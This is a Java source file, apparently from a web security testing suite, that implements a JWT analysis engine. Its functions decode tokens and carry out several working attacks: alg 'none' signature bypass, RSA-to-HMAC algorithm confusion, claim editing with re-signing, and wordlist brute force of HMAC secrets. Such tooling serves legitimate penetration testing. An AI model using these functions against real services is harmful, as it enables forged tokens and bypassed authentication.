package com.ironsuite.core.jwt;

import com.google.gson.Gson;
import com.google.gson.reflect.TypeToken;

import javax.crypto.Mac;
import javax.crypto.spec.SecretKeySpec;
import java.lang.reflect.Type;
import java.nio.charset.StandardCharsets;
import java.security.InvalidKeyException;
import java.security.NoSuchAlgorithmException;
import java.util.Arrays;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

/**
 * JWT (JSON Web Token) analysis engine.
 * <p>
 * Provides decode, manipulation, and attack capabilities for JWT tokens including:
 * <ul>
 *   <li>None algorithm bypass</li>
 *   <li>Algorithm confusion (RSA → HMAC) attack</li>
 *   <li>Claim manipulation with re-signing</li>
 *   <li>Secret brute-force</li>
 * </ul>
 * </p>
 */
public final class JwtAnalyzer {

    private static final Gson GSON = new Gson();
    private static final Type MAP_TYPE = new TypeToken<Map<String, Object>>() {}.getType();

    // ── JWT Token record ───────────────────────────────────────────────

    /**
     * Decoded JWT token.
     *
     * @param header    decoded header claims
     * @param payload   decoded payload claims
     * @param signature raw signature bytes
     * @param rawParts  the three (or two) raw Base64URL-encoded parts
     */
    public record JwtToken(
            Map<String, Object> header,
            Map<String, Object> payload,
            byte[] signature,
            String[] rawParts
    ) {
        @Override
        public String toString() {
            return "JwtToken{header=%s, payload=%s, signatureLength=%d}"
                    .formatted(header, payload, signature != null ? signature.length : 0);
        }

        @Override
        public boolean equals(Object o) {
            if (this == o) return true;
            if (!(o instanceof JwtToken other)) return false;
            return header.equals(other.header) &&
                    payload.equals(other.payload) &&
                    Arrays.equals(signature, other.signature);
        }

        @Override
        public int hashCode() {
            int result = header.hashCode();
            result = 31 * result + payload.hashCode();
            result = 31 * result + Arrays.hashCode(signature);
            return result;
        }
    }

    // ── Decode ─────────────────────────────────────────────────────────

    /**
     * Decode a JWT token string into its component parts.
     *
     * @param token the JWT string (header.payload.signature or header.payload)
     * @return decoded JwtToken
     * @throws IllegalArgumentException if the token format is invalid
     */
    public JwtToken decode(String token) {
        if (token == null || token.isBlank()) {
            throw new IllegalArgumentException("Token must not be null or blank");
        }

        String[] parts = token.split("\\.", -1); // -1 to keep trailing empty strings
        if (parts.length < 2 || parts.length > 3) {
            throw new IllegalArgumentException(
                    "Invalid JWT format: expected 2 or 3 parts, got " + parts.length);
        }

        // Decode header
        String headerJson = new String(base64UrlDecode(parts[0]), StandardCharsets.UTF_8);
        Map<String, Object> header = GSON.fromJson(headerJson, MAP_TYPE);

        // Decode payload
        String payloadJson = new String(base64UrlDecode(parts[1]), StandardCharsets.UTF_8);
        Map<String, Object> payload = GSON.fromJson(payloadJson, MAP_TYPE);

        // An empty or literal-"null" segment makes Gson hand back null; fail fast here rather
        // than let the null surface as an opaque NPE inside equals()/manipulateClaim() later.
        if (header == null || payload == null) {
            throw new IllegalArgumentException(
                    "Invalid JWT: header and payload must decode to JSON objects");
        }

        // Decode signature (may be empty or absent)
        byte[] signature;
        if (parts.length == 3 && !parts[2].isEmpty()) {
            signature = base64UrlDecode(parts[2]);
        } else {
            signature = new byte[0];
        }

        return new JwtToken(header, payload, signature, parts);
    }

    // ── None Algorithm Attack ──────────────────────────────────────────

    /**
     * Create a modified token with algorithm set to "none" and an empty signature.
     * <p>
     * This exploits servers that accept unsigned tokens when the alg header is "none".
     * </p>
     *
     * @param token the original JWT token string
     * @return modified token with alg:none and trailing dot (no signature)
     */
    public String noneAlgorithm(String token) {
        JwtToken decoded = decode(token);

        // Modify header
        Map<String, Object> newHeader = new LinkedHashMap<>(decoded.header());
        newHeader.put("alg", "none");

        // Re-encode
        String headerB64 = base64UrlEncode(GSON.toJson(newHeader).getBytes(StandardCharsets.UTF_8));
        String payloadB64 = base64UrlEncode(
                GSON.toJson(decoded.payload()).getBytes(StandardCharsets.UTF_8));

        return headerB64 + "." + payloadB64 + ".";
    }

    // ── Algorithm Confusion Attack ─────────────────────────────────────

    /**
     * Perform an algorithm confusion attack by switching from RSA to HMAC-SHA256,
     * using the RSA public key as the HMAC secret.
     * <p>
     * This exploits servers that use the same key variable for both RSA verification
     * and HMAC verification, allowing an attacker to sign with the public key.
     * </p>
     *
     * @param token     the original JWT token string
     * @param publicKey the RSA public key bytes to use as the HMAC secret
     * @return modified token signed with HS256 using the public key
     */
    public String algorithmConfusion(String token, byte[] publicKey) {
        JwtToken decoded = decode(token);

        // Modify header to use HS256
        Map<String, Object> newHeader = new LinkedHashMap<>(decoded.header());
        newHeader.put("alg", "HS256");

        String headerB64 = base64UrlEncode(GSON.toJson(newHeader).getBytes(StandardCharsets.UTF_8));
        String payloadB64 = base64UrlEncode(
                GSON.toJson(decoded.payload()).getBytes(StandardCharsets.UTF_8));

        String signingInput = headerB64 + "." + payloadB64;
        byte[] signature = signHmac("HS256", signingInput.getBytes(StandardCharsets.UTF_8), publicKey);
        String signatureB64 = base64UrlEncode(signature);

        return headerB64 + "." + payloadB64 + "." + signatureB64;
    }

    // ── Claim Manipulation ─────────────────────────────────────────────

    /**
     * Sign an arbitrary (edited) header and payload with the given HMAC secret,
     * producing a complete {@code header.payload.signature} token. The signing
     * algorithm is read from the header's {@code alg} claim (default HS256).
     * <p>
     * This is the primitive behind the "edit &amp; re-sign" workflow: the operator
     * freely edits the decoded header/payload JSON, then re-signs.
     * </p>
     *
     * @param headerJson  the header as a JSON object string
     * @param payloadJson the payload as a JSON object string
     * @param secret      the HMAC secret to sign with (null treated as empty)
     * @return a signed JWT string
     * @throws IllegalArgumentException if either JSON is null or does not parse to an object
     */
    public String sign(String headerJson, String payloadJson, String secret) {
        if (headerJson == null || payloadJson == null) {
            throw new IllegalArgumentException("Header and payload JSON must not be null");
        }
        Map<String, Object> header;
        Map<String, Object> payload;
        try {
            // Header/payload are operator-editable text: turn Gson's unchecked parse failure into
            // the checked-style IllegalArgumentException callers (e.g. the JWT panel) already handle.
            header = GSON.fromJson(headerJson, MAP_TYPE);
            payload = GSON.fromJson(payloadJson, MAP_TYPE);
        } catch (com.google.gson.JsonParseException ex) {
            throw new IllegalArgumentException("Header/payload is not valid JSON: " + ex.getMessage(), ex);
        }
        if (header == null || payload == null) {
            throw new IllegalArgumentException("Header and payload must be JSON objects");
        }

        String alg = (String) header.getOrDefault("alg", "HS256");
        String headerB64 = base64UrlEncode(GSON.toJson(header).getBytes(StandardCharsets.UTF_8));
        String payloadB64 = base64UrlEncode(GSON.toJson(payload).getBytes(StandardCharsets.UTF_8));

        String signingInput = headerB64 + "." + payloadB64;
        byte[] key = (secret == null ? "" : secret).getBytes(StandardCharsets.UTF_8);
        String signatureB64 = base64UrlEncode(
                signHmac(alg, signingInput.getBytes(StandardCharsets.UTF_8), key));

        return signingInput + "." + signatureB64;
    }

    /**
     * Modify a claim in the token payload and re-sign with the provided secret.
     *
     * @param token    the original JWT token string
     * @param claim    the claim name to modify
     * @param newValue the new claim value
     * @param secret   the HMAC secret to re-sign with
     * @return modified and re-signed token
     */
    public String manipulateClaim(String token, String claim, Object newValue, String secret) {
        JwtToken decoded = decode(token);

        Map<String, Object> newPayload = new LinkedHashMap<>(decoded.payload());
        newPayload.put(claim, newValue);

        // Re-sign through the shared signing primitive (alg is read from the header there).
        return sign(GSON.toJson(decoded.header()), GSON.toJson(newPayload), secret);
    }

    // ── Brute Force Secret ─────────────────────────────────────────────

    /**
     * Attempt to brute-force the HMAC signing secret from a wordlist.
     *
     * @param token    the JWT token string
     * @param wordlist list of candidate secrets
     * @return the matching secret, or null if none matched
     */
    public String bruteForceSecret(String token, List<String> wordlist) {
        JwtToken decoded = decode(token);
        String alg = (String) decoded.header().getOrDefault("alg", "HS256");

        // Reconstruct the signing input
        String signingInput = decoded.rawParts()[0] + "." + decoded.rawParts()[1];
        byte[] signingInputBytes = signingInput.getBytes(StandardCharsets.UTF_8);
        byte[] targetSignature = decoded.signature();

        if (targetSignature == null || targetSignature.length == 0) {
            return null; // Cannot brute-force an unsigned token
        }

        for (String candidate : wordlist) {
            try {
                byte[] candidateSig = signHmac(alg,
                        signingInputBytes,
                        candidate.getBytes(StandardCharsets.UTF_8));
                if (Arrays.equals(candidateSig, targetSignature)) {
                    return candidate;
                }
            } catch (Exception e) {
                // Skip invalid candidates
            }
        }
        return null;
    }

    // ── HMAC Signing ───────────────────────────────────────────────────

    /**
     * Compute HMAC signature.
     *
     * @param algorithm JWT algorithm name (HS256, HS384, HS512)
     * @param data      the data to sign
     * @param key       the secret key bytes
     * @return HMAC signature bytes
     */
    private byte[] signHmac(String algorithm, byte[] data, byte[] key) {
        String macAlgorithm = switch (algorithm) {
            case "HS256" -> "HmacSHA256";
            case "HS384" -> "HmacSHA384";
            case "HS512" -> "HmacSHA512";
            default -> throw new IllegalArgumentException("Unsupported HMAC algorithm: " + algorithm);
        };

        try {
            Mac mac = Mac.getInstance(macAlgorithm);
            SecretKeySpec secretKey = new SecretKeySpec(key, macAlgorithm);
            mac.init(secretKey);
            return mac.doFinal(data);
        } catch (NoSuchAlgorithmException | InvalidKeyException e) {
            throw new RuntimeException("HMAC computation failed: " + e.getMessage(), e);
        }
    }

    // ── Base64URL helpers ──────────────────────────────────────────────

    /**
     * Base64 URL encode without padding.
     */
    private String base64UrlEncode(byte[] data) {
        return Base64.getUrlEncoder().withoutPadding().encodeToString(data);
    }

    /**
     * Base64 URL decode (handles both padded and unpadded input).
     */
    private byte[] base64UrlDecode(String data) {
        return Base64.getUrlDecoder().decode(data);
    }
}
